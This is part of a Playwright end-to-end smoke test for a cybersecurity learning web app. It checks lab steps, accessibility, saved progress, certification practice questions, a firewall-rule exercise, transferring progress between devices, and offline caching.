    if (await rows.nth(3).getAttribute("aria-pressed") !== "true") problems.push("Read this line @" + width + ": ArrowDown didn't move to the next line");
    if (!(await page.locator("#lab-anat .lr-guide").textContent()).includes("client IP")) problems.push("Read this line @" + width + ": field guide missing");
    const parts = page.locator("#lab-anat [data-anat-part]");
    await parts.first().waitFor();
    if (await parts.count() < 2) problems.push("Read this line @" + width + ": expected several selectable fields");
    // A selection must clear an active filter, otherwise the corresponding source line can remain hidden.
    await page.locator("#lab-f").fill("no-such-log-value-should-match");
    await parts.nth(0).click();
    if (await page.locator("#lab-f").inputValue() !== "") problems.push("Read this line @" + width + ": selecting a field did not clear the log filter");
    if (await parts.nth(0).getAttribute("aria-pressed") !== "true") problems.push("Read this line @" + width + ": selected field is not announced as pressed");
    if (!(await page.locator("#lab-pre mark").count())) problems.push("Read this line @" + width + ": selected value was not highlighted in the CLI");
    await parts.nth(1).click();
    if (await parts.nth(0).getAttribute("aria-pressed") !== "false" || await parts.nth(1).getAttribute("aria-pressed") !== "true") problems.push("Read this line @" + width + ": changing fields did not move the selected state");
    await parts.nth(1).click();
    if (await parts.nth(1).getAttribute("aria-pressed") !== "false" || await page.locator("#lab-pre mark").count()) problems.push("Read this line @" + width + ": clicking the selected field again did not clear the highlight");
    await parts.nth(0).focus(); await page.keyboard.press("Enter");
    if (await parts.nth(0).getAttribute("aria-pressed") !== "true") problems.push("Read this line @" + width + ": keyboard activation did not select a field");
    await overflow(page, "Read this line @" + width);
    await page.close();
  }
});

// Keyboard accessibility: the first Tab reveals the skip link and Enter moves focus to main.
await journey("skip navigation", async () => {
  const page = await open("#today", 390, "dark");
  await page.keyboard.press("Tab");
  const first = await page.evaluate(() => ({ text: document.activeElement?.textContent?.trim(), href: document.activeElement?.getAttribute("href"), top: document.activeElement?.getBoundingClientRect().top }));
  if (first.href !== "#main" || !/skip to main content/i.test(first.text || "") || first.top < 0) problems.push("skip navigation: first Tab does not reveal the skip link");
  await page.keyboard.press("Enter");
  const target = await page.evaluate(() => ({ id: document.activeElement?.id, tag: document.activeElement?.tagName }));
  if (target.id !== "main") problems.push(`skip navigation: Enter did not focus main (focused ${target.id || target.tag})`);
  await page.close();
  // On any other page, skipping must keep you on that page (left to the browser, "#main" routed to the home page).
  const lesson = await open("#lesson-phishing", 1280, "light");
  await lesson.keyboard.press("Tab"); await lesson.keyboard.press("Enter"); await lesson.waitForTimeout(400);
  const after = await lesson.evaluate(() => ({ hash: location.hash, h1: document.querySelector("main h1")?.textContent, focus: document.activeElement?.id }));
  if (after.hash !== "#lesson-phishing" || !/phishing/i.test(after.h1 || "") || after.focus !== "main") problems.push(`skip navigation: on a lesson the skip link left the page (${JSON.stringify(after)})`);
  await lesson.close();
});

// Progress survives a full reload, including on the phone-sized layout.
await journey("progress persistence", async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 900 }, reducedMotion: "reduce" });
  page.setDefaultTimeout(15000);
  page.on("pageerror", e => problems.push(`progress persistence: page error: ${e.message}`));
  await page.addInitScript(() => {
    localStorage.setItem("pn-theme", "dark");
    localStorage.setItem("patch-notes-progress", JSON.stringify({ xp: 125, done: {}, labs: {}, missions: {}, agency: {} }));
  });
  await page.goto(base + "#progress");
  await page.waitForFunction(() => /uid=intern/i.test(document.querySelector("main .view-head .eyebrow")?.innerText || ""));
  const before = await page.locator("main .view-head .eyebrow").innerText();
  await page.reload();
  await page.waitForFunction(() => /uid=intern/i.test(document.querySelector("main .view-head .eyebrow")?.innerText || ""));
  const after = await page.locator("main .view-head .eyebrow").innerText();
  if (!/uid=intern/i.test(before)) problems.push(`progress persistence: expected intern rank after restore, saw "${before}"`);
  if (after !== before) problems.push(`progress persistence: rank changed after reload ("${before}" -> "${after}")`);
  await page.close();
});

// 2. An evidence lab, answered from its own content, to the end.
await journey("lab slow-network", async () => {
  const lab = labs.find(l => l.id === "slow-network"), page = await open("#lab-slow-network", 390, "light");
  await page.waitForSelector("#lab-steps");
  for (const [i, st] of lab.steps.entries()) {
    // Options are shown in a mixed order, so pick the right one by its text, not its authored position.
    if (st.type === "choice") await page.evaluate(([i, text]) => [...document.querySelectorAll(`.lab-step[data-i="${i}"] .opt`)].find(o => o.textContent.trim() === text).click(), [i, st.options[st.answer]]);
    else { await page.fill(`#ans-${i}`, st.answers[0]); await page.evaluate(i => document.querySelector(`[data-form="${i}"]`).requestSubmit(), i); }
  }
  const solved = await page.evaluate(() => document.querySelectorAll(".lab-step.got").length);
  if (solved !== lab.steps.length) problems.push(`lab slow-network: ${solved} of ${lab.steps.length} steps solved`);
  await page.close();
});

// 3. Shadow an Agency shift from clocking in to "Your turn", then start working it.
await journey("shadow shift-01", async () => {
  const page = await open("#agency-shift-01", 390, "light");
  await page.waitForSelector("#ag-tap");
  await page.evaluate(() => document.querySelector("#ag-tap").click());
  await page.waitForSelector("#ag-dossier:not([hidden])", { timeout: 20000 });
  await page.waitForSelector("#ag-desk-go");
  await page.evaluate(() => { document.querySelector('[name="ag-level"][value="shadow"]').click(); document.querySelector("#ag-desk-go").click(); });
  await page.waitForSelector("#ag-sh-h");
  let steps = 1;
  while (await page.evaluate(() => { const b = document.querySelector("#ag-sh-next"); if (b) b.click(); return !!b; })) if (++steps > 120) break;
  if (!(await page.$('[data-turn="guided"]'))) problems.push(`shadow shift-01: never reached "Your turn" (${steps} steps)`);
  else {
    await page.evaluate(() => document.querySelector('[data-turn="guided"]').click());
    if (!(await page.evaluate(() => !document.querySelector("#ag-desk").hidden && document.querySelectorAll("#ag-queue li").length > 0))) problems.push("shadow shift-01: Your turn didn't open the desk");
  }
  await overflow(page, "shadow shift-01");
  await page.close();
});

// 3b. Work a shift by hand, guided: clock in, close every alert through the real close form (leaving part-way and
// carrying on once), then the handover
// form and the debrief. The engine is unit-tested; this checks the desk's form wiring actually drives it.
await journey("work shift-01", async () => {
  const page = await open("#agency-shift-01", 390, "light");
  await page.waitForSelector("#ag-tap");
  await page.evaluate(() => document.querySelector("#ag-tap").click());
  await page.waitForSelector("#ag-dossier:not([hidden])", { timeout: 20000 });
  await page.waitForSelector("#ag-desk-go");
  await page.evaluate(() => document.querySelector("#ag-desk-go").click());  // guided is the default
  await page.waitForSelector("#ag-desk:not([hidden])", { timeout: 10000 });
  for (let guard = 0; guard < 12; guard++) {
    const opened = await page.evaluate(() => { const b = document.querySelector("#ag-queue button.ag-qitem:not(.closed)"); if (b) { b.click(); return true; } return false; });
    if (opened && await page.$("#ag-closeform")) {
      await page.evaluate(() => document.querySelector("#ag-fill")?.click());   // "Show me the answer" fills the form
      await page.waitForTimeout(80);
      await page.evaluate(() => document.querySelector("#ag-closeform")?.requestSubmit());
      await page.waitForTimeout(120);
    }
    await page.evaluate(() => document.querySelector("#ag-wait")?.click());  // let late alerts arrive
    await page.waitForTimeout(80);
    if (guard === 1) {  // leave part-way, come back and carry on: the shift is saved on the device
      const closed = await page.$$eval("#ag-queue button.ag-qitem.closed", l => l.length), clock = await page.textContent("#ag-clock");
      await page.evaluate(() => { location.hash = "#agency"; });
      await page.waitForTimeout(300);
      await page.evaluate(() => { location.hash = "#agency-shift-01"; });
      await page.waitForSelector("#ag-carry", { timeout: 10000 }).catch(() => problems.push("work shift-01: no Carry on after leaving part-way"));
      await page.evaluate(() => document.querySelector("#ag-carry")?.click());
      await page.waitForSelector("#ag-desk:not([hidden])", { timeout: 10000 });
      const again = [await page.$$eval("#ag-queue button.ag-qitem.closed", l => l.length), await page.textContent("#ag-clock")];
      if (again[0] !== closed || again[1] !== clock) problems.push(`work shift-01: resumed at ${again} not ${closed},${clock}`);
    }
    if (await page.evaluate(() => { const q = [...document.querySelectorAll("#ag-queue button.ag-qitem")]; return q.length > 0 && q.every(b => b.classList.contains("closed")); })) break;
  }
  if (!(await page.$("#ag-handform"))) { problems.push("work shift-01: handover form never appeared"); await page.close(); return; }
  await page.evaluate(() => { document.querySelector("#ag-hfill")?.click(); document.querySelector("#ag-handform")?.requestSubmit(); });
  await page.waitForSelector("#ag-debrief:not([hidden])", { timeout: 5000 }).catch(() => problems.push("work shift-01: no debrief after handover"));
  if (!/Clocked out/.test(await page.evaluate(() => document.querySelector("#ag-d-h")?.innerText || ""))) problems.push("work shift-01: debrief didn't render");
  if (!(await page.evaluate(() => !!document.querySelector("#ag-debrief .ag-job .job-roles a[href^='#path-']")))) problems.push("work shift-01: debrief has no On the job links");
  if (await page.evaluate(() => localStorage.getItem("pn-shift:shift-01"))) problems.push("work shift-01: the part-way save outlived the finished shift");
  await overflow(page, "work shift-01");
  await page.close();
});

// Network Engineer is a guided career journey: the opening lesson is available, later stops stay closed,
// and finishing that lesson opens the Network Builder as the next practical step.
await journey("Network Engineer pathway opens one connected stop at a time", async () => {
  const page = await open("#path-network-engineer", 1280, "dark", null);
  const rows = page.locator(".steps > li");
  if (await rows.count() !== 23) problems.push(`Network Engineer: expected 23 stops, found ${await rows.count()}`);
  if (!(await rows.nth(0).locator('a[href="#lesson-networking"]').count())) problems.push("Network Engineer: the first stop is not the networking introduction");
  if (await rows.nth(1).locator("a").count()) problems.push("Network Engineer: Network Builder opened before the first lesson was completed");
  await page.close();
  const started = { xp: 0, done: { networking: "2026-12-01" }, labs: {}, missions: {}, agency: {}, paths: {} };
  const next = await open("#path-network-engineer", 390, "light", started);
  if (!(await next.locator('.steps > li').nth(1).locator('a[href="#lab-network-builder"]').count())) problems.push("Network Engineer: completing the introduction did not open Network Builder");
  if (await next.locator('.steps > li').nth(2).locator("a").count()) problems.push("Network Engineer: later practical work opened before Network Builder was complete");
  await overflow(next, "Network Engineer pathway @390");
  await next.close();
});

// The guided Network Builder course, rather than optional Free build goals, completes the pathway's second stop.
await journey("Network Engineer guided course unlocks the next chapter", async () => {
  const started = { xp: 0, done: { networking: "2026-12-01" }, labs: {}, missions: {}, agency: {}, paths: {} };
  const page = await open("#path-network-engineer", 1280, "dark", started);
  await page.evaluate(() => { for (const k of ["pn-nb-course-v2", "pn-nb-course-complete-v2", "pn-netbuilder", "pn-nb-mode"]) localStorage.removeItem(k); });
  await page.locator('.steps > li').nth(1).locator('a[href="#lab-network-builder"]').click();
  await page.waitForSelector('#nb-course [data-c="do"]', { timeout: 15000 });
  for (let i = 0; i < 40; i++) {
    if (await page.locator("#nb-course").innerText().then(t => t.includes("Course finished"))) break;
    await page.locator('#nb-course [data-c="do"]').click();
    await page.waitForSelector('#nb-course [data-c="next"]', { timeout: 5000 });
    await page.locator('#nb-course [data-c="next"]').click();
  }
  if (!(await page.locator("#nb-course").innerText()).includes("Course finished")) problems.push("Network Engineer: guided Network Builder course did not finish");
  if (await page.evaluate(() => localStorage.getItem("pn-nb-course-complete-v2")) !== "1") problems.push("Network Engineer: finishing the guided course did not save its completion marker");
  await page.locator('#nb-svg [data-node="S1"]').click();
  await page.locator('#nb-side [data-tab="console"]').click();
  if (!(await page.locator("#nb-out").innerText()).includes("Mac Address Table")) problems.push("Network Builder: the guided MAC-learning step did not show the switch MAC table in the CLI");
  await page.locator('#nb-svg [data-node="PC1"]').click();
  await page.locator('#nb-side [data-tab="console"]').click();
  if (!(await page.locator("#nb-out").innerText()).includes("192.168.1.20")) problems.push("Network Builder: the guided ARP-cache step did not show PC2's local IP-to-MAC mapping");
  const back = page.locator('#nb-course a.btn[href="#path-network-engineer"]');
  if (!(await back.count())) problems.push("Network Builder: course completion does not offer a direct return to the Network Engineer pathway");
  else await back.click();
  await page.waitForFunction(() => location.hash === "#path-network-engineer");
  await page.waitForSelector('.steps[data-trail="network-engineer"]');
  if (!(await page.locator('.steps[data-trail="network-engineer"] > li').nth(2).locator('a[href="#lab-cable-wiring"]').count())) problems.push("Network Engineer: completing the guided course did not unlock cable practice");
  await page.close();
});

// 4. "Learn the basics" puts you on a route: the bar shows the stop, going deeper keeps it, and Next stop moves along it.
await journey("route", async () => {
  const page = await open("", 390, "dark");
  await page.click(".start-card >> nth=0");   // a role card on the home page opens that path's ladder
  await page.waitForTimeout(400);
  await page.click(".steps a >> nth=0");       // start the route at the ladder's first stop
  await page.waitForTimeout(400);
  const bar = async () => page.evaluate(() => { const t = document.getElementById("trail"); return t && !t.hidden ? t.innerText.replace(/\s+/g, " ") : ""; });
  if (!/Stop 1 of \d+/.test(await bar())) problems.push(`route: no route bar on the first stop (${await bar() || "hidden"})`);
  // Going deeper on the stop's topic (its next stage) keeps you at that stop, not on a side trip.
  if (await page.evaluate(() => { const n = document.querySelector("main .loopwrap a.loop-node"); if (n) n.click(); return !!n; })) {
    await page.waitForTimeout(800);
    if (!/going deeper.*Stop 1 of \d+/i.test(await bar())) problems.push(`route: going deeper lost the stop (${await bar() || "hidden"})`);
    if (!(await page.$("main .loop-node.here"))) problems.push("route: the topic steps don't show where you are");
    await page.goBack(); await page.waitForTimeout(400);
  }
  await page.click("#trail .trail-nav .btn.brand");
  await page.waitForTimeout(300);
  if (!/Stop 2 of \d+/.test(await bar())) problems.push(`route: Next stop didn't reach stop 2 (${await bar() || "hidden"})`);
  await page.close();
});

// Security+ has two versions (23 Dec): someone new gets SY0-801, choosing "Before 11 June 2027" swaps the whole site to
// SY0-701 and it stays after a reload, and someone who had already practised SY0-701 is left on it.
await journey("choose which Security+ version to study", async () => {
  const page = await open("#cert-security-plus", 390, "dark");
  const shown = () => page.evaluate(() => ({ eyebrow: document.querySelector(".article .eyebrow").textContent, route: document.querySelector('a.btn[href^="#path-security-plus"]').getAttribute("href"), certs: DATA.certs.filter(c => /Security/.test(c.name)).map(c => c.exam).join() }));
  const expect = async (exam, route, when) => { const s = await shown(); if (!s.eyebrow.includes(exam) || s.route !== route || s.certs !== exam) problems.push(`Security+ version, ${when}: ${JSON.stringify(s)}`); };
  await page.waitForSelector(".cert-version");
  await expect("SY0-801", "#path-security-plus-v8", "for someone new");
  await page.click(".cert-version label:has([value='security-plus'])");
  await expect("SY0-701", "#path-security-plus", "after choosing the older one");
  await page.reload(); await page.waitForSelector(".cert-version");
  await expect("SY0-701", "#path-security-plus", "after a reload");
  await page.click(".cert-version label:has([value='security-plus-v8'])");
  // A shared question and a new one both load with their text, under SY0-801's objectives.
  const qs = await page.evaluate(async () => { const c = DATA.certs.find(x => x.id === "security-plus-v8"); await loadQuestions(c); return { blank: c.questions.filter(q => !q.stem || !q.options).length, six: c.questions.filter(q => q.objective === "2.6").length, pbq: c.pbqs.every(q => q.title) }; });
  if (qs.blank || qs.six < 6 || !qs.pbq) problems.push(`Security+ SY0-801 questions didn't load: ${JSON.stringify(qs)}`);
  await page.click('[data-practice-obj="2.6"]'); await page.waitForSelector(".ex-opts");
  await page.evaluate(() => localStorage.setItem("patch-notes-progress", JSON.stringify({ xp: 5, exam: { "sp-1.0-7": { r: 1, w: 0, last: 1 } } })));
  await page.goto(base + "#today"); await page.reload(); await page.goto(base + "#cert-security-plus"); await page.waitForSelector(".cert-version");
  await expect("SY0-701", "#path-security-plus", "for someone already practising it");
  await page.close();
});

// 5. A PBQ answered by hand: choose every answer in its selects, check, see 100%, and find the best score saved on the
// exam page. Then a firewall PBQ built rule by rule. Grading is unit-tested; this checks the page's wiring drives it.
await journey("PBQ answered by hand", async () => {
  const page = await open("#pbq-np-pbq-ports", 390, "light");
  await page.waitForSelector(".pbq-match select");
  const answers = await page.evaluate(() => Object.fromEntries(DATA.certs.find(c => c.id === "network-plus").pbqs.find(q => q.id === "np-pbq-ports").items.map(i => [i.id, i.answer])));
  for (const [id, a] of Object.entries(answers)) await page.selectOption(`select[data-id="${id}"]`, a);
  await page.click('[data-act="check"]');
  if (!/8 of 8 parts right \(100%\)/.test(await page.textContent(".pbq-score"))) problems.push("PBQ: answering every item right didn't score 100%");
  await page.goto(base + "#cert-network-plus"); await page.waitForSelector(".pbq-panel");
  if (!/best 100%/i.test(await page.locator(".pbq-panel").textContent())) problems.push("PBQ: the best score wasn't saved to the exam page");
  await page.goto(base + "#pbq-sp-pbq-firewall"); await page.waitForSelector('select[data-r="0"][data-f="action"]');
  const rules = [["allow", "tcp", "any", "10.0.0.5", "443"], ["allow", "tcp", "10.0.5.0/24", "10.0.0.5", "22"], ["deny", "any", "any", "any", "any"]];
  for (const [k, r] of rules.entries()) for (const [j, f] of ["action", "proto", "src", "dst", "port"].entries()) await page.selectOption(`select[data-r="${k}"][data-f="${f}"]`, r[j]);
  await page.click('[data-act="check"]');
  if (!/9 of 9 parts right/.test(await page.textContent(".pbq-score"))) problems.push("PBQ: a correct firewall rule set didn't score 9 of 9");
  await overflow(page, "#pbq-sp-pbq-firewall @390");
  await page.close();
});

// Wide screens: the Agency page (view-wide) is centred, not pushed right (it was, by double centring, above ~1600 px).
await journey("agency on a wide screen", async () => {
  const page = await open("#agency-shift-01", 1920, "dark");
  await page.waitForSelector("#agency-root");
  const r = await page.evaluate(() => { const b = document.querySelector("#agency-root").getBoundingClientRect(), m = document.querySelector("main").getBoundingClientRect(); return { left: Math.round(b.left - m.left), right: Math.round(m.right - b.right) }; });
  if (Math.abs(r.left - r.right) > 4) problems.push(`agency on a wide screen: not centred (${r.left} px left, ${r.right} px right)`);
  await page.close();
});

// Card pictures must look different, not just have different names: two re-encoded copies of one picture slipped
// through once (cia-triad and cia-which-pillar). The browser decodes each card and compares a 16 x 16 difference hash:
// a re-encoded copy scores 0 of 256, the closest genuinely different cards (16 Nov) about 22.
await journey("no two card pictures are the same image", async () => {
  const page = await browser.newPage(); await page.goto(base);
  const files = readdirSync(new URL("../site/img/cards/", import.meta.url)).filter(f => f.endsWith(".webp"));
  await page.waitForLoadState("networkidle");
  const hashes = [];
  for (const f of files) hashes.push(await page.evaluate(async f => {
    const img = new Image(); img.src = "img/cards/" + f;
    try { await img.decode(); } catch (e) { return [f, null]; }
    const c = document.createElement("canvas"); c.width = 17; c.height = 16; const x = c.getContext("2d"); x.drawImage(img, 0, 0, 17, 16);
    const d = x.getImageData(0, 0, 17, 16).data, g = i => d[i * 4] * 0.3 + d[i * 4 + 1] * 0.59 + d[i * 4 + 2] * 0.11;
    let bits = ""; for (let r = 0; r < 16; r++) for (let k = 0; k < 16; k++) bits += g(r * 17 + k) > g(r * 17 + k + 1) ? "1" : "0";
    return [f, bits];
  }, f));
  const broken = hashes.filter(h => !h[1]).map(h => h[0]);
  if (broken.length) problems.push(`card pictures that won't load: ${broken.join(", ")}`);
  const ok = hashes.filter(h => h[1]);
  for (let i = 0; i < ok.length; i++) for (let j = i + 1; j < ok.length; j++) {
    let dist = 0; for (let k = 0; k < 256; k++) dist += ok[i][1][k] !== ok[j][1][k];
    if (dist <= 8) problems.push(`card pictures look identical: ${ok[i][0]} and ${ok[j][0]}`);
  }
  await page.close();
});

// Move to another device (15 Dec): the You page makes a link holding the progress; a second browser opens it, sees
// what it holds and brings it across. Nothing is sent anywhere: the record rides in the part after #.
await journey("move progress to another device by link and QR code", async () => {
  const one = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce" }), a = await one.newPage();
  const sent = []; a.on("request", r => { if (/move\//.test(r.url()) || (r.method() === "POST")) sent.push(r.url()); });
  const mine = { xp: 345, done: { networking: "2026-12-01" }, labs: { vlans: "2026-12-02" }, log: [{ d: "2026-12-02", why: "Lab done", n: 30 }] };
  await a.addInitScript(pr => { try { localStorage.setItem("patch-notes-progress", JSON.stringify(pr)); localStorage.setItem("pn-hello", "1"); } catch (e) {} }, mine);
  await a.goto(base + "#progress"); await a.waitForSelector("#mv-link");
  const link = await a.inputValue("#mv-link");
  if (!/#move\/1[A-Za-z0-9_-]+$/.test(link)) problems.push(`move: the link looks wrong: ${link.slice(0, 60)}`);
  if (!(await a.locator(".mv-qr svg path").count())) problems.push("move: no QR code for a small record");
  if (sent.length) problems.push("move: making the link sent a request: " + sent[0].slice(0, 80));
  const two = await browser.newContext({ viewport: { width: 390, height: 844 }, reducedMotion: "reduce" }), b = await two.newPage();
  b.on("pageerror", e => problems.push("move: page error: " + e.message));
  await b.goto(link.replace(/^https?:\/\/[^/]+\/?/, base)); await b.waitForSelector("#mv-yes");
  if (!/345/.test(await b.locator(".mv-compare").textContent())) problems.push("move: the confirm table doesn't show the link's XP");
  await b.click("#mv-yes"); await b.waitForFunction(() => location.hash === "#progress");
  const got = await b.evaluate(() => JSON.parse(localStorage.getItem("patch-notes-progress") || "{}"));
  if (got.xp !== 345 || !got.done?.networking || !got.labs?.vlans) problems.push("move: the progress didn't arrive");
  if (await b.evaluate(() => (sessionStorage.getItem("pn-crumbs") || "").includes("move/"))) problems.push("move: the link was kept in the trail");
  await b.goto(base + "#move/1broken"); await b.waitForSelector("#mv-in h1");
  if (!/didn't open/.test(await b.locator("#mv-in h1").textContent())) problems.push("move: a damaged link wasn't refused");
  await one.close(); await two.close();
});

// The page shell (23 Dec audit): each page names itself in the tab, nothing jumps as it loads, and a picture's words are big
// enough to read on a phone (the VLAN diagram's port names were 5 px).
await journey("titles, a steady load and readable pictures", async () => {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, isMobile: true, reducedMotion: "reduce" });
  await ctx.addInitScript(() => { localStorage.setItem("pn-hello", "1"); window.__cls = 0; new PerformanceObserver(l => { for (const e of l.getEntries()) if (!e.hadRecentInput) window.__cls += e.value; }).observe({ type: "layout-shift", buffered: true }); });
  const seen = new Map();
  for (const r of ["today", "learn", "lesson-malware", "lesson-certificates", "lab-vlans", "lab-win-ip", "lab-tool-pipe", "cert-network-plus"]) {
    const page = await ctx.newPage(); await page.goto(base + "#" + r); await page.waitForTimeout(1200);
    const g = await page.evaluate(() => { let small = null, px = 99; for (const t of document.querySelectorAll("main svg text")) { if (t.closest("[data-tiny]") || !t.getBoundingClientRect().width || !t.textContent.trim()) continue; const m = t.getScreenCTM(), f = parseFloat(getComputedStyle(t).fontSize) * Math.hypot(m.a, m.b); if (f && f < px) { px = f; small = t.textContent.trim(); } } return { title: document.title, cls: window.__cls, small, px }; });
    if (seen.has(g.title) || !g.title.includes("Patch Notes")) problems.push(`title: #${r} is "${g.title}", as #${seen.get(g.title)}`);
    seen.set(g.title, r);
    if (g.cls > 0.1) problems.push(`layout shift: #${r} moves ${g.cls.toFixed(2)} as it loads`);
    if (g.px < 8.9) problems.push(`picture words: #${r} "${g.small}" is ${g.px.toFixed(1)}px at 390`);
    await page.close();
  }
  await ctx.close();
});

// The first screen (24 Dec): the headline and buttons show before the app arrives, and are the same size once it has.
await journey("first screen before the app", async () => {
  for (const width of [390, 1280]) {
    const ctx = await browser.newContext({ viewport: { width, height: 900 }, serviceWorkers: "block" }), page = await ctx.newPage(); let go;
    const held = new Promise(r => { go = r; });
    await page.route(/\/(app|data)\.[0-9a-f]{10}\.js$/, async r => { await held; await r.continue(); });
    await page.goto(base, { waitUntil: "commit" });
    const size = () => page.evaluate(() => { const h = document.querySelector(".hh-title").getBoundingClientRect(), b = document.querySelector(".hh-cta .btn").getBoundingClientRect(); return [h.top, h.height, b.top, b.width]; });
    await page.waitForSelector(".hh-title", { timeout: 8000 }); await page.waitForSelector(".hh-cta .btn"); await page.evaluate(() => document.fonts.ready); await page.waitForTimeout(300);
    const before = await size(); go(); await page.waitForSelector(".how-title"); await page.waitForTimeout(300);
    const after = await size(); if (before.some((x, i) => Math.abs(x - after[i]) > 2)) problems.push(`first screen: the hero moves at ${width} when the app arrives (${before} to ${after})`);
    await ctx.close();
  }
});

// Offline: after one online visit the service worker (static/sw.js) serves the page and a lesson with no connection.
await journey("works offline after a visit", async () => {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce" }), page = await ctx.newPage();
  await page.goto(base); await page.evaluate(() => localStorage.setItem("pn-hello", "1"));
  await page.evaluate(() => navigator.serviceWorker.ready);
  // The stylesheet is a linked file (5 Dec, audit A3), stored when the worker installs: it must be there before the reload.
  await page.waitForFunction(async () => !!(await caches.match(document.querySelector('link[href^="site."]')?.href || "-")), null, { timeout: 10000 })
    .catch(() => problems.push("offline: the stylesheet wasn't stored when the worker installed"));
  await page.reload();
  // The lesson opens on its Explore view (11 Dec); the photo is one press away.
  await page.goto(base + "#lesson-malware"); await page.waitForSelector(".xc-malware .xc-o");
  await page.click('[data-view="photo"]'); await page.waitForSelector(".sc-spot");  // the photo scene, and its image
  await page.waitForFunction(() => document.querySelector(".sc-photo img")?.complete);
  // The worker stores its copy after the image has loaded: wait until it's really in the cache (CI is slower).
  await page.waitForFunction(async () => !!(await caches.match(document.querySelector(".sc-photo img").currentSrc, { ignoreSearch: true })), null, { timeout: 10000 })
    .catch(() => problems.push("offline: the lesson's photo was never stored in the cache"));
  await ctx.setOffline(true); await page.reload();
  await page.waitForSelector(".xc-malware .xc-o", { timeout: 8000 }).catch(() => problems.push("offline: the lesson's Explore view didn't load from the cache"));
  await page.click('[data-view="photo"]'); await page.waitForSelector(".sc-spot", { timeout: 8000 });
  // As online: give the image time to finish loading (from the cache) before measuring it. CI's slower runner measured too
  // early on 19 Nov and reported a photo that was cached and loading fine.
  await page.waitForFunction(() => document.querySelector(".sc-photo img")?.complete, null, { timeout: 8000 }).catch(() => {});
  if (!(await page.evaluate(() => document.querySelector(".sc-photo img")?.naturalWidth))) problems.push("offline: the lesson's photo didn't load from the cache");
  if (!/Malware/i.test(await page.locator("h1").first().textContent())) problems.push("offline: the lesson didn't load from the cache");
  // A lesson never opened, and a glossary explanation, work offline too: the worker stored their text when it installed (24 Dec).
  await page.goto(base + "#lesson-risk"); await page.waitForSelector("#l-example", { timeout: 8000 }).catch(() => problems.push("offline: a lesson not opened before didn't load"));
  await page.goto(base + "#glossary"); await page.waitForSelector(".gl-item p", { timeout: 8000 }).catch(() => problems.push("offline: the glossary didn't load"));
  if (!(await page.evaluate(() => [...document.styleSheets].some(sh => /\/site\.[0-9a-f]{10}\.css$/.test(sh.href || "") && sh.cssRules.length > 100))))
    problems.push("offline: the page lost its stylesheet");
  await ctx.close();
});

await browser.close(); server.close();
if (problems.length) { console.error(problems.join("\n")); console.error(`\n${problems.length} problem(s)`); process.exit(1); }
console.log(`Smoke test passed: ${ROUTES.length} routes at desktop and phone, signature features on ${Object.keys(SIGNATURE).length} pages, a lab, a shadowed shift, a route, two PBQs and offline.`);
